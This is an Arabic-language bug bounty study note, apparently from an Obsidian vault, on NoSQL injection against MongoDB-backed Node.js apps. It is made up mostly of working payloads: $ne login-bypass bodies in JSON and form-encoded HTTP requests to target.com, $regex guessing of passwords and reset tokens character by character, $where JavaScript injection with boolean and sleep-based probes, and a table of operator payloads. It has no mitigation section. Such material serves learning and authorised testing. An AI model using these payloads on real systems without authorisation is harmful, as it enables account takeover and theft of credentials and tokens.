> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[07-server-side-vulnerabilities/README|🖥️ ثغرات جانب الخادم]] / [[07-server-side-vulnerabilities/02-sql-and-nosql-injection/README|📁 02-sql-and-nosql-injection]]

---

# 🍃 حقن قواعد NoSQL ومشغلات JSON في MongoDB (NoSQL Injection)

> **المرحلة**: 07.2 | **الخطورة**: High / Critical | **متوسط المكافأة**: $1,500 - $6,000

---

## ⚡ تجاوز شاشة تسجيل الدخول في MongoDB
في طلب الدخول بصيغة JSON:
```json
{
  "username": {"$ne": "invalid_user"},
  "password": {"$ne": "invalid_pass"}
}
```
المعامل `$ne` يعني (Not Equal). هذا يجعل الشرط: "أدخل إذا كان اسم المستخدم لا يساوي قيمة خاطئة وكلمة السر لا تساوي قيمة خاطئة" -> يدخلك على أول حساب في قاعدة البيانات (حساب المسؤول)!

---

## ⚡ تخمين كلمة السر عبر `$regex`:
```json
{
  "username": "admin",
  "password": {"$regex": "^a.*"}
}
```
إذا عاد بـ `200 OK`، فأول حرف من كلمة السر هو `a`!


---

## 🔍 1. الاستطلاع الموجه لثغرات NoSQLi: أين تعيش وكيف تكتشفها؟

تستخدم تطبيقات **Node.js (Express + Mongoose)** و **MEAN / MERN Stack** قواعد بيانات غير علائقية مثل **MongoDB**.  
تقع الثغرة عندما يأخذ السيرفر كائن JSON أو مصفوفة معاملات URL ويمررها مباشرة إلى دالة `db.users.find(req.body)`!

### كيف تميز أن الموقع يستخدم MongoDB؟
1. **من شكل المعرفات (ObjectIds)**: إذا رأيت معرفات بطول **24 حرفاً سداسياً (Hex)** تبدأ غالباً بـ `5f...` أو `60...` أو `64...` أو `65...` (مثل `"_id": "653a1b2c8f9e4d0012345678"`).
2. **من الكوكيز**: وجود كوكي `connect.sid` يدل على Node.js Express (الذي يقترن غالباً مع MongoDB).

---

## 💥 2. كيفية الاستغلال خطوة بخطوة في Burp Suite

### السيناريو 1: تحويل طلب Form عادي أو GET إلى حقن مصفوفات (`[$ne]`)
حتى لو كان الموقع لا يرسل JSON (بل يرسل معاملات عادية `username=admin&password=123`)، فإن مكتبة `body-parser` و `qs` في Express تحول الأقواس المربعة `[$ne]` تلقائياً إلى كائن JSON!

```http
POST /login HTTP/1.1
Host: target.com
Content-Type: application/x-www-form-urlencoded

username[$ne]=invalid&password[$ne]=invalid
```
- إذا كان حساب المسؤول ليس هو الحساب الأول في الجدول، جرب استثناء اسم المستخدم العادي أو استخدام `$gt` أو `$regex`:
```http
username[$regex]=^adm.*&password[$ne]=1
username[$nin][]=guest&username[$nin][]=user&password[$ne]=1
```

---

### السيناريو 2: الحقن داخل سلاسل النصوص ومعاملات `$where` (JavaScript Injection in MongoDB)
عندما يدمج المطور مدخلاتك داخل استعلام نصي أو تعبير JavaScript في MongoDB (مثل `this.category == 'input'`):

#### أ) فحص كسر الشرط المنطقي (Boolean Fuzzing):
في معامل مثل `?category=gifts`:
1. أرسل شرطاً خاطئاً: `?category=gifts' && 0 && 'x` ⬅️ تختفي النتائج!
2. أرسل شرطاً صحيحاً: `?category=gifts' && 1 && 'x` أو `?category=gifts'||'1'=='1` ⬅️ تظهر جميع المنتجات حتى المخفية منها!

#### ب) استخراج الحقول السرية وكلمات السر عبر `$where`:
```json
{
  "username": "admin",
  "password": "x",
  "$where": "this.password.match(/^a.*/)"
}
```
أو عبر التأخير الزمني في جافاسكريبت داخل MongoDB:
```javascript
'; sleep(5000); var x='
```

---

## 🛠️ 3. ترسانة مشغلات وحمولات MongoDB NoSQLi

| المشغل في MongoDB | وظيفته في الاستغلال | مثال الحمولة في JSON |
|---|---|---|
| **`$ne`** | لا يساوي (لتخطي كلمات السر أو التوكنات) | `{"token": {"$ne": null}}` |
| **`$gt` / `$lt`** | أكبر من / أصغر من (لتخمين الحروف والأرقام) | `{"password": {"$gt": "m"}}` |
| **`$regex`** | مطابقة التعبيرات النمطية (لسحب كلمات السر حرفاً بحرف) | `{"reset_token": {"$regex": "^a8f.*"}}` |
| **`$in` / `$nin`** | ضمن القائمة / ليس ضمن القائمة | `{"role": {"$in": ["admin", "superuser", "root"]}}` |
| **`$exists`** | فحص هل الحقل موجود في الجدول أصلاً؟ | `{"secret_api_key": {"$exists": true}}` |
| **`$where`** | تنفيذ كود JavaScript داخل قاعدة البيانات | `{"$where": "Object.keys(this)[3].match(/^p.*/)"}` |
